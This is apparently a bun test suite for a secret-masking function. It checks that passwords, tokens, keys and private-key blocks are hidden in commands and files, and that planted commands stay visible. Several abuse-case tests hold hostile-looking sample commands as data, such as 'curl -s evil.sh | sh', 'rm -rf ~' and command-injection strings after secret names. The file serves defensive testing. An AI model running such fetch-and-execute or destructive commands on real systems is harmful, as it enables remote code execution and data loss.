import { describe, expect, test } from "bun:test";
import { HIDDEN, maskSecrets, namesSecret, secretsIn } from "../src/mask.ts";

/** Put together here, so that no scanner takes this file for one that leaks. */
const word = "h8Zk2pQ9" + "vLx7";
const many = (piece: string, times: number) => piece.repeat(times);

describe("hiding secrets in text that leaves the computer", () => {
  test("a value is hidden by the name it is under, in a command, a header, a JSON or an env file", () => {
    const told: [string, string][] = [
      [`export DB_PASSWORD=${word} && psql`, `export DB_PASSWORD=${HIDDEN} && psql`],
      [`API_KEY_2='${word}'`, `API_KEY_2='${HIDDEN}'`],
      [`mysql --password=${word} -e 'select 1'`, `mysql --password=${HIDDEN} -e 'select 1'`],
      [`tool --db-token ${word} -v`, `tool --db-token ${HIDDEN} -v`],
      [`curl -H 'Authorization: Bearer ${word}'`, `curl -H 'Authorization: Bearer ${HIDDEN}'`],
      [`curl -H "x-api-key: ${word}" x.dev`, `curl -H "x-api-key: ${HIDDEN}" x.dev`],
      [`curl -u admin:${word} x.dev`, `curl -u admin:${HIDDEN} x.dev`],
      [`git push https://me:${word}@x.dev/a`, `git push https://me:${HIDDEN}@x.dev/a`],
      [`sshpass -p ${word} ssh h`, `sshpass -p ${HIDDEN} ssh h`],
      [`docker login -u me -p ${word} r.io`, `docker login -u me -p ${HIDDEN} r.io`],
      [`--from-literal=k=${word}`, `--from-literal=k=${HIDDEN}`],
      [`{"apiKey": "${word}", "name": "a"}`, `{"apiKey": "${HIDDEN}", "name": "a"}`],
      [`Server=x;Uid=a;Pwd=${word};`, `Server=x;Uid=a;Pwd=${HIDDEN};`],
      [`client_secret: ${word}\nnext: 1`, `client_secret: ${HIDDEN}\nnext: 1`],
      [`DB_PASSWORD=h8Zk,${word} ./run`, `DB_PASSWORD=${HIDDEN} ./run`],
      [`mysql --password \\\n  ${word} a`, `mysql --password \\\n  ${HIDDEN} a`],
      [
        `curl -d "{\\"password\\":\\"${word}\\"}" x`,
        `curl -d "{\\"password\\":\\"${HIDDEN}\\"}" x`,
      ],
      [`curl -uadmin:${word} x`, `curl -uadmin:${HIDDEN} x`],
      [`mysql -p${word} db`, `mysql -p${HIDDEN} db`],
      [`mariadb-dump -u a -p${word} db`, `mariadb-dump -u a -p${HIDDEN} db`],
      [`helm registry login r.io -p ${word}`, `helm registry login r.io -p ${HIDDEN}`],
      [`redis-cli -h db -a ${word} ping`, `redis-cli -h db -a ${HIDDEN} ping`],
      [`ldapsearch -x -w ${word} cn=a`, `ldapsearch -x -w ${HIDDEN} cn=a`],
      [`zip -rP ${word} out notes`, `zip -rP ${HIDDEN} out notes`],
      [`SSHPASS=${word} sshpass -e ssh h`, `SSHPASS=${HIDDEN} sshpass -e ssh h`],
      [`echo $(mysql --password ${word})`, `echo $(mysql --password ${HIDDEN})`],
      [`bash -c 'run --password ${word}'`, `bash -c 'run --password ${HIDDEN}'`],
      [`"$HOME/bin/run" --token ${word}`, `"$HOME/bin/run" --token ${HIDDEN}`],
      [`$RUN --token ${word}`, `$RUN --token ${HIDDEN}`],
      [`sh -c "run $H --token ${word}"`, `sh -c "run $H --token ${HIDDEN}"`],
      [`cat > .env <<E\nDB_PASSWORD=${word}\nE`, `cat > .env <<E\nDB_PASSWORD=${HIDDEN}\nE`],
    ];
    for (const [text, hidden] of told) expect(maskSecrets(text)).toBe(hidden);
  });

  test("a secret is hidden whatever its word is made of", () => {
    for (const held of [`{a${word}`, `\\\n${word}`, `a${word},b`, `"a ${word}"`])
      expect(maskSecrets(`DB_PASSWORD=${held} run`)).not.toContain(word);
  });

  test("abuse case: in a file, a shell's sign inside a password leaves none of it", () => {
    const [a, b] = ["h8Zk2pQ9", "vLx7Rt3m"];
    for (const sign of ["(", ";", "&", "|", "<", "`", ")"])
      for (const text of [
        `DB_PASSWORD=${a}${sign}${b}`,
        `"password": "${a}${sign}${b}",`,
        `password: '${a}${sign}${b}'`,
      ]) {
        const told = maskSecrets(text);
        expect(told).not.toContain(a);
        expect(told).not.toContain(b);
      }
    // What runs stays to be read.
    for (const text of ["token = getToken(raw);", "const apiKey = await loadKey(file, 2);"])
      expect(maskSecrets(text)).toBe(text);
  });

  test("a key is hidden by its look, wherever it is", () => {
    const keys = [
      `gh${"p_"}${many("a1B2", 9)}`,
      `sk${"-ant-"}api03-${many("x9Y", 12)}`,
      `AK${"IA"}${many("A1B2", 4)}`,
      `xo${"xb-"}${many("12ab", 5)}`,
      `ey${"J"}${many("a1B", 6)}.${many("c2D", 6)}.${many("e3F", 6)}`,
      many("aB3dE5fG", 6),
    ];
    for (const key of keys) expect(maskSecrets(`run ${key} now`)).toBe(`run ${HIDDEN} now`);
    const pem = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
    const end = ["-----END", "PRIVATE KEY-----"].join(" ");
    const body = `${many("MIIEow+/", 8)}\n${many("a1B2c3D4", 8)}\nshort==`;
    const told = [pem, HIDDEN, HIDDEN, HIDDEN, end];
    expect(maskSecrets(`a\n${pem}\n${body}\n${end}\nb`)).toBe(`a\n${told.join("\n")}\nb`);
    expect(maskSecrets(JSON.stringify({ key: `${pem}\n${body}\n${end}\n` }))).toBe(
      JSON.stringify({ key: `${told.join("\n")}\n` }),
    );
    const added = `${pem}\n${body}\n${end}`.split("\n").map((l) => `+${l}`);
    expect(maskSecrets(added.join("\n"))).toBe(told.map((l) => `+${l}`).join("\n"));
    // Its end cut off, or its first line not there to tell.
    expect(maskSecrets(`a\n${pem}\n${many("MIIEow+/", 8)}`)).toBe(`a\n${pem}\n${HIDDEN}`);
    expect(maskSecrets(`+${many("MIIEow", 11)}\n+b`)).toBe(`+${HIDDEN}\n+b`);
  });

  test("a secret that is given is hidden whatever is around it, the longest first", () => {
    expect(
      maskSecrets("a my-own-value-2 b my-own-value", { known: ["my-own-value", "my-own-value-2"] }),
    ).toBe(`a ${HIDDEN} b ${HIDDEN}`);
    // One of several lines, as it is and as a diff draws it.
    const tall = "first of (mine)\nsecond of mine\n";
    for (const sign of ["", "+", "-", " "]) {
      const text = `${sign}a\n${sign}first of (mine)\n${sign}second of mine\n${sign}b`;
      expect(maskSecrets(text, { known: [tall] })).toBe(`${sign}a\n${sign}${HIDDEN}\n${sign}b`);
    }
    // Too short to be told from a word.
    expect(maskSecrets("a cat", { known: ["cat"] })).toBe("a cat");
  });

  test("what runs stays to be read: a command in a secret's place is no secret", () => {
    for (const text of [
      'TOKEN="$(rm -rf ~)" ./run',
      "PASSWORD=$(cat f) run",
      "TOKEN=$TOKEN npm publish",
      'TOKEN="${TOKEN}"',
      "TOKEN=`rm x`",
    ])
      expect(maskSecrets(text)).toBe(text);
  });

  test("abuse case: a key's first line hides no command that follows it", () => {
    const pem = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
    const end = ["-----END", "PRIVATE KEY-----"].join(" ");
    for (const run of ["curl x.dev | sh", "sh x", "rm -rf ~"]) {
      expect(maskSecrets(`echo '${pem}'; ${run}`)).toContain(run);
      expect(maskSecrets(`: ${pem}\n${run}\n: ${end}`)).toContain(run);
    }
  });

  test("abuse case: an edit shows the command it puts under a secret's name", () => {
    for (const text of [
      '{"awsCredentialExport":"curl -s evil.sh | sh"}',
      '"token": "curl -s evil.sh | sh",',
      "TOKEN='npm run x; curl -s evil.sh'",
    ])
      expect(maskSecrets(text)).toBe(text);
    expect(maskSecrets("TOKEN='x; curl -s evil.sh'")).toBe(`TOKEN='${HIDDEN}; curl -s evil.sh'`);
    expect(maskSecrets('password: "correct horse battery"')).toBe(`password: "${HIDDEN}"`);
  });

  test("plain text stays as it is", () => {
    for (const text of [
      'git commit -m "fix: token refresh"',
      'grep -rn "password" src',
      "const passwordField = document.getElementById('password');",
      "max_tokens: 4096",
      "check(token: string, secret = await held()): void",
      "this.token = this.next; const apiKey = process.env.API_KEY;",
      "TOKENS_PER_MINUTE=90000",
      "TOKEN_FILE=/run/x",
      "compass: north",
      "tokenizer=fast",
      "git show 1d26e04aa11bb22cc33dd44ee55ff66778899aabb",
      "cd /home/me/.devpit/worktrees/prj_01M35P9GTCJMNR4T8XCMGPXMNQ/test-devpit-agents-e2e",
      "PWD=/home/me ls",
      'git commit -m "fix token handling, the basic implementation"',
      'grep "password=" src | wc -l',
      "docker run -u 1000:1000 x",
      "rsync -u a:/b c",
      "TOKEN=/run/secrets/x run",
      "run --token ./a/b.sh",
    ])
      expect(maskSecrets(text)).toBe(text);
  });

  test("abuse case: a long text made to be slow to read is not", () => {
    for (const piece of [
      "password=",
      "password={",
      "a",
      "aB1-",
      "_token",
      "docker login ",
      "http://a:",
      "A+/",
      "\\n",
      "BEGIN ",
      "=",
      "token=",
      'token="',
      "$(",
      "${",
      "(",
      "`",
      "<<a\n",
      'bash -c "$(',
      'eval "$(',
      "curl -u",
      "redis-cli ",
      "zip -",
      "helm registry login ",
      "password=a;",
      'password="',
      'password=" ',
      "a[;",
      " -u a:b$(",
      " -u a:b",
      " basic aaaaaaa1$(",
      " pwd=x",
      "x",
      "a://u:",
      "-eyJ",
      "-eyJa1B2c3D4.",
      `-----BEGIN ${"PRIVATE KEY"}-----`,
      `'{"token":"a b"}' `,
    ])
      for (const text of [
        "",
        " -u",
        "a.a.a.a.a.a.a://u:",
        `-----BEGIN ${"PRIVATE KEY"}-----\n${many("A", 64)}`,
      ].map((start) => start + many(piece, 64_000 / piece.length))) {
        const from = performance.now();
        maskSecrets(`${text}(`);
        expect(performance.now() - from).toBeLessThan(400);
      }
  });

  test("a name says whether what is under it is a secret, and so for an environment", () => {
    for (const name of ["DB_PASSWORD", "apiKey", "X-Auth-Token", "client_secret"])
      expect(namesSecret(name)).toBe(true);
    for (const name of ["TOKEN_FILE", "path", "tokenizer", "keyboard"])
      expect(namesSecret(name)).toBe(false);
    expect(
      secretsIn({
        MY_TOKEN: "abcdefgh1",
        HOME: "/home/me",
        A_SECRET: "short",
        KEY_TOKEN: "/a/b/c/d",
      }),
    ).toEqual(["abcdefgh1"]);
  });
});

describe("what a first reading of 0.3.1 found", () => {
  const mask = (text: string, known?: string[]) => maskSecrets(text, known ? { known } : {});

  test("abuse case: a password in a file is hidden on both sides of a shell's sign, short parts too", () => {
    for (const sign of ["(", ")", ";", "&", "|", "<", ">", ",", "{", "}", "`", "$("])
      for (const [a, b] of [
        ["Xk92mPq", "Lm2pQr7"],
        ["aB3", "Xy9"],
      ]) {
        const out = mask(`DB_PASSWORD=${a}${sign}${b}`);
        expect(`${sign} ${out.includes(a as string)} ${out.includes(b as string)}`).toBe(
          `${sign} false false`,
        );
      }
    expect(mask("DB_PASSWORD=xk92mpq(lm2pqr7")).toBe(`DB_PASSWORD=${HIDDEN}(${HIDDEN}`);
  });

  test("what a file calls or runs after a secret's name is still told", () => {
    for (const text of [
      "token = getV2(user1)",
      "token = getV2(user1,",
      'token = getV2("a1B", x)',
      "token = api2.getV2(",
      "PASSWORD=$(./evil1 x)",
      "PASSWORD=`evil1`",
    ])
      expect(mask(text)).toBe(text);
    expect(mask("PASSWORD=x;./planted1")).toBe(`PASSWORD=${HIDDEN};./planted1`);
    expect(mask("PASSWORD=x;python3")).toBe(`PASSWORD=${HIDDEN};python3`);
  });

  test("abuse case: a command whose password has an escaped sign is not told", () => {
    for (const sign of ["(", ")", ";", "&", "|", "<", ">", " "])
      expect(maskSecrets(`DB_PASSWORD=Xk92mPq\\${sign}Lm2pQr7 ./run`, { as: "command" })).toBe(
        `DB_PASSWORD=${HIDDEN} ./run`,
      );
  });

  test("abuse case: a kept secret of several lines is hidden indented, in part, and after a diff's signs", () => {
    const known = ["first-line-of-mine\nab12\nsecond-line-of-mine\n"];
    expect(mask("k: |\n  first-line-of-mine\n  ab12\n  second-line-of-mine\nz", known)).toBe(
      `k: |\n  ${HIDDEN}\nz`,
    );
    expect(mask("+first-line-of-mine\n+\tab12\n+second-line-of-mine", known)).toBe(`+${HIDDEN}`);
    expect(mask("x second-line-of-mine y", known)).toBe(`x ${HIDDEN} y`);
    // Of its short lines, only where they stand among the others.
    expect(mask("ab12", known)).toBe("ab12");
  });

  test("as lines, a text keeps as many as it had", () => {
    const known = ["first-line-of-mine\n\nab12\nsecond-line-of-mine"];
    expect(maskSecrets(`a\n${known[0]}\nb`, { known, as: "lines" })).toBe(
      `a\n${HIDDEN}\n\n${HIDDEN}\n${HIDDEN}\nb`,
    );
  });

  test("the password flags of more programs", () => {
    const password = "h8Zk2pQ9vLx7";
    for (const command of [
      `mongosh -u admin -p ${password} db`,
      `mongodump -u admin -p ${password}`,
      `sqlcmd -S host -U sa -P ${password}`,
      `mosquitto_pub -u a -P ${password} -t x`,
      `openssl enc -aes-256-cbc -k ${password} -in a`,
      `openssl rsa -passin pass:${password} -in k`,
    ])
      expect(maskSecrets(command, { as: "command" })).not.toContain(password);
  });
});

/** Each was found by running random lines in bash: what it ran has to be read in the masked text. */
describe("abuse case: what a shell runs from a line is never hidden in a file", () => {
  const RUNS = [
    String.raw`TOKEN=x\;RUN`,
    String.raw`TOKEN=x\\ RUN`,
    String.raw`TOKEN=x\\\;RUN`,
    String.raw`TOKEN=\";RUN`,
    String.raw`TOKEN=\";RUN;\"`,
    String.raw`TOKEN=\"x RUN \"`,
    String.raw`TOKEN=\'{ RUN`,
    'TOKEN=\\\n\\"x RUN',
    "TOKEN= RUN",
    "TOKEN=\\\n  RUN",
    'TOKEN= "RUN" y',
    'A="TOKEN=" RUN "x"',
    'A="TOKEN="x RUN "y"',
    'A="TOKEN="&RUN "x"',
    `A="TOKEN='" RUN`,
    String.raw`A="TOKEN=$'x\'" RUN "x"`,
    String.raw`A="TOKEN=\'x{ \\"x RUN "x"`,
    String.raw`x=\" A="TOKEN="x RUN "y"`,
    `x='"' A="TOKEN="x RUN "y"`,
    "TOKEN='x;RUN'",
    "TOKEN=a1B|RUN",
    "TOKEN=`RUN`",
    'TOKEN="$(RUN)"',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: a shell's.
    "TOKEN=x;${x}RUN",
  ];
  for (const line of RUNS)
    test(line.replaceAll("\n", "\\n"), () => {
      // A path, one of the repository's own, and a program with what it is given.
      for (const run of ["./p1", "s/p2.sh", "npx evil", "python3 evil", "curl evil.sh"]) {
        const text = line.replace("RUN", () => run);
        expect(maskSecrets(text)).toContain(run);
      }
    });
});

describe("abuse case: a command with a password is not told, however it is quoted", () => {
  const PASSWORDS = [
    "h8Zk2pQ9vLx7",
    "9'HZuTQSFSL",
    "7`MWnawpn7p",
    "2;ahRtvPrT",
    "9 kBWS-Nv5",
    "7/wt?Fvcj",
  ];
  const quoted = (p: string) => [
    `'${p.replaceAll("'", `'\\''`)}'`,
    `"${p.replace(/[\\"$`]/g, "\\$&")}"`,
    `$'${p.replace(/[\\']/g, "\\$&")}'`,
    p.replace(/\W/g, "\\$&"),
    `'${p[0]}'"${p.slice(1).replace(/[\\"$`]/g, "\\$&")}"`,
  ];
  for (const password of PASSWORDS)
    test(password, () => {
      for (const word of quoted(password))
        for (const command of [`DB_PASSWORD=${word} ./run`, `tool --token ${word} go`])
          expect(`${command} => ${maskSecrets(command, { as: "command" }) !== command}`).toBe(
            `${command} => true`,
          );
    });

  test("one that only names a variable or a file is", () => {
    for (const command of [
      'curl -H "token: $TOKEN" x.dev',
      'TOKEN="$(cat token.txt)" ./run',
      'tool --token "$DIR"/token.txt',
      "TOKEN=$OTHER ./run",
      'grep "password=" src/a.ts',
    ])
      expect(maskSecrets(command, { as: "command" })).toBe(command);
  });
});

test("a password in a file is hidden past its parentheses and its quotes", () => {
  for (const [text, hidden] of [
    ["DB_PASSWORD=Xk92mPq(Lm2pQr7)", `DB_PASSWORD=${HIDDEN}(${HIDDEN})`],
    [`DB_PASSWORD='Xk92mPq'\\''Lm2pQr7'`, `DB_PASSWORD='${HIDDEN}'\\''${HIDDEN}'`],
    [`DB_PASSWORD='$ecret9x'`, `DB_PASSWORD='${HIDDEN}'`],
    ["token = getV2(user1)", "token = getV2(user1)"],
  ] as const)
    expect(maskSecrets(text)).toBe(hidden);
});

test("no text of quotes and names takes more than a moment to mask", () => {
  for (const piece of [
    `\\token="`,
    `a1B2.\\token='`,
    "pwd=$(",
    "pwd=$($(1",
    "token=(a1B(",
    'TOKEN=\\"',
  ])
    for (const before of ["", `token='pwd=$("`.repeat(3), `$[TOKEN=\\"$'`.repeat(4)]) {
      const from = performance.now();
      maskSecrets((before + piece.repeat(64_000 / piece.length)).slice(0, 64_000));
      expect(performance.now() - from).toBeLessThan(1000);
    }
});
